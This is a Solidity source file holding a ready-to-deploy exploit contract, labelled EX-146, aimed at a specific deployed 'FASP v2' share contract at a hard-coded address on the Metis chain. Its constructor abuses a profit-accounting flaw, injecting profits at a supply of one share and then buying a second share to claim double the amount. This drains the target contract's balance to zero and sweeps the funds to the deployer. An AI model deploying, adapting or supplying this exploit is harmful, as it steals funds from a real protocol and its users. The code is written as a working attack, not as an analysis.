// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface IFASPAtom {
    function buyShares(address sharesSubject, uint256 amount) external payable;
    function injectProfits(address profitsSubject, address[] calldata sharesSubjects, uint256[] calldata profitsAmounts) external;
    function claimProfits(address player, address sharesSubject, address profitsSubject) external;
    function getBuyPrice(address sharesSubject, uint256 amount) external view returns (uint256);
    function getBuyPriceAfterFee(address sharesSubject, uint256 amount) external view returns (uint256);
    function getProfitsTokenList() external view returns (address[] memory);
    function getUnrealizedProfitsOf(address player, address sharesSubject, address profitsSubject) external view returns (uint256);
}

interface IERC20Atom {
    function balanceOf(address who) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
}

/// @title EX-146 Arena of Faith FASP v2 share-profit inflation executor.
/// @notice Atomic constructor-only exploit. Deploy with msg.value = A + getBuyPriceAfterFee(contract,1)
///         where A = B0 + price and B0 is FASP's native METIS (0xDead MVM_Coinbase) balance.
///         The constructor buys the free first share, injects A at supply 1, buys one more share
///         (autoRealize list omits 0xDead), claims 2A (draining FASP to 0), and sweeps all proceeds
///         to the deployer. Any state change or failed assumption reverts atomically.
contract AofAtom {
    address public constant FASP = 0x55Bfdeafb30B54eeEa5783189df5F74268753007;
    address public constant METIS_ERC20 = 0xDeadDeAddeAddEAddeadDEaDDEAdDeaDDeAD0000;
    uint256 public constant EXPECTED_CHAIN_ID = 1088;

    error WrongChain();
    error NoBalance();
    error ProfitTokenListed();
    error UnexpectedPrice();
    error RealizationNotInflated();
    error ResidualNotZero();
    error SweepFailed();

    constructor() payable {
        if (block.chainid != EXPECTED_CHAIN_ID) revert WrongChain();

        address[] memory listed = IFASPAtom(FASP).getProfitsTokenList();
        for (uint256 i; i < listed.length; ++i) {
            if (listed[i] == METIS_ERC20) revert ProfitTokenListed();
        }

        uint256 B0 = IERC20Atom(METIS_ERC20).balanceOf(FASP);
        if (B0 == 0) revert NoBalance();

        // 1. Free first share: sharesSupply == 0 -> 1 and our balance == 1.
        IFASPAtom(FASP).buyShares(address(this), 1);

        // 2. Price of the second share at supply == 1. Use A = B0 + price so claim(2A) drains FASP to 0.
        uint256 price = IFASPAtom(FASP).getBuyPrice(address(this), 1);
        uint256 cost = IFASPAtom(FASP).getBuyPriceAfterFee(address(this), 1);
        uint256 A = B0 + price;
        if (msg.value < A + cost) revert UnexpectedPrice();

        // 3. Inject A native METIS (0xDead) at supply 1 -> beacon height += A.
        address[] memory subjects = new address[](1);
        subjects[0] = address(this);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = A;
        if (!IERC20Atom(METIS_ERC20).approve(FASP, A)) revert SweepFailed();
        IFASPAtom(FASP).injectProfits(METIS_ERC20, subjects, amounts);

        // 4. Buy one more share: unlisted 0xDead is not auto-realized, balance becomes 2 at height A.
        IFASPAtom(FASP).buyShares{value: cost}(address(this), 1);
        if (IFASPAtom(FASP).getUnrealizedProfitsOf(address(this), address(this), METIS_ERC20) != 2 * A) {
            revert RealizationNotInflated();
        }

        // 5. Claim 2A; FASP starts B0, received A + price, so this leaves FASP exactly 0.
        IFASPAtom(FASP).claimProfits(address(this), address(this), METIS_ERC20);
        if (IERC20Atom(METIS_ERC20).balanceOf(FASP) != 0) revert ResidualNotZero();

        // 6. Sweep entire native/0xDead balance (principal + profit) to deployer.
        uint256 bal = IERC20Atom(METIS_ERC20).balanceOf(address(this));
        if (!IERC20Atom(METIS_ERC20).transfer(msg.sender, bal)) revert SweepFailed();
    }

    receive() external payable {}
}
